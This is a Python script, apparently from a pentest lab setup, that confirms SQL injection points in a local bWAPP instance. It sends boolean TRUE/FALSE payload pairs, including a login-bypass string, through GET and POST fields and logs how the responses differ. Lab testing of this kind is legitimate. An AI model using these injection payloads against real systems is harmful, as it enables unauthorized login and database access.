"""Read-only boolean-pair verification for the SQLi pages sqlmap capped.

Each page receives a TRUE predicate and a FALSE predicate; a material
difference in the response (bytes/status/redirect) is the manual oracle.  No
rows are extracted and no write query is sent.
"""
from __future__ import annotations

import hashlib
import json
import sys
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path

ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(ROOT))

from app import db, sessions  # noqa: E402
from app.scheduler import resolve_project  # noqa: E402

BASE = "http://127.0.0.1:8081"
OUT = ROOT / "labs" / "bwapp" / "manual-sqli-boolean-2026-11-12.json"


class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def _request(method: str, url: str, cookie: str, body: bytes | None = None,
             headers: dict | None = None):
    all_headers = {"Cookie": cookie} if cookie else {}
    if headers:
        all_headers.update(headers)
    if body is not None:
        all_headers["Content-Type"] = "application/x-www-form-urlencoded"
    request = urllib.request.Request(url, data=body, headers=all_headers,
                                     method=method)
    opener = urllib.request.build_opener(_NoRedirect)
    try:
        with opener.open(request, timeout=15) as response:
            text = response.read().decode("utf-8", "replace")
            return response.status, text, response.headers.get("Location", "")
    except urllib.error.HTTPError as exc:
        text = exc.read().decode("utf-8", "replace")
        return exc.code, text, exc.headers.get("Location", "")
    except Exception as exc:                       # noqa: BLE001 - probe
        return None, str(exc), ""


def _digest(text: str) -> str:
    return hashlib.sha256(text.encode("utf-8", "replace")).hexdigest()[:16]


def main() -> int:
    project = resolve_project("bwapp-r4")
    cookie = sessions.jar_for(project, "login", "127.0.0.1:8081") or ""
    rows = []
    for page in ({"bug_id": 29, "route": "/sqli_5.php"},
                 {"bug_id": 16, "route": "/sqli_10-1.php"},
                 {"bug_id": 27, "route": "/sqli_15.php"}):
        url = BASE + page["route"]
        true_q = "1' OR '1'='1"
        false_q = "1' AND '1'='2"
        tcode, ttext, tloc = _request(
            "GET", url + "?title=" + urllib.parse.quote(true_q), cookie)
        fcode, ftext, floc = _request(
            "GET", url + "?title=" + urllib.parse.quote(false_q), cookie)
        rows.append({
            "bug_id": page["bug_id"], "route": page["route"], "method": "GET",
            "param": "title", "true_status": tcode, "true_bytes": len(ttext),
            "true_hash": _digest(ttext), "false_status": fcode,
            "false_bytes": len(ftext), "false_hash": _digest(ftext),
            "true_location": tloc, "false_location": floc,
            "verified": (tcode is not None and fcode is not None
                         and (tcode != fcode or tloc != floc
                              or abs(len(ttext) - len(ftext)) >= 200
                              or _digest(ttext) != _digest(ftext))),
        })

    for page in ({"bug_id": 18, "route": "/sqli_3.php"},
                 {"bug_id": 19, "route": "/sqli_16.php"}):
        url = BASE + page["route"]
        true_body = urllib.parse.urlencode(
            {"login": "test' OR '1'='1' -- -", "password": "x"}).encode()
        false_body = urllib.parse.urlencode(
            {"login": "test' AND '1'='2' -- -", "password": "x"}).encode()
        tcode, ttext, tloc = _request("POST", url, cookie, true_body)
        fcode, ftext, floc = _request("POST", url, cookie, false_body)
        rows.append({
            "bug_id": page["bug_id"], "route": page["route"], "method": "POST",
            "param": "login", "true_status": tcode, "true_bytes": len(ttext),
            "true_hash": _digest(ttext), "false_status": fcode,
            "false_bytes": len(ftext), "false_hash": _digest(ftext),
            "true_location": tloc, "false_location": floc,
            "verified": (tcode is not None and fcode is not None
                         and (tcode != fcode or tloc != floc
                              or abs(len(ttext) - len(ftext)) >= 200
                              or _digest(ttext) != _digest(ftext))),
        })

    payload = {"generated_at": db.now_iso(), "target": BASE,
               "note": "boolean TRUE/FALSE pair, read-only SELECT predicates; "
                       "no data extracted",
               "rows": rows,
               "verified": sum(1 for row in rows if row["verified"])}
    OUT.write_text(json.dumps(payload, ensure_ascii=False, indent=2) + "\n",
                   encoding="utf-8")
    for row in rows:
        print(json.dumps(row, ensure_ascii=False))
    print(f"verified={payload['verified']} written={OUT}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
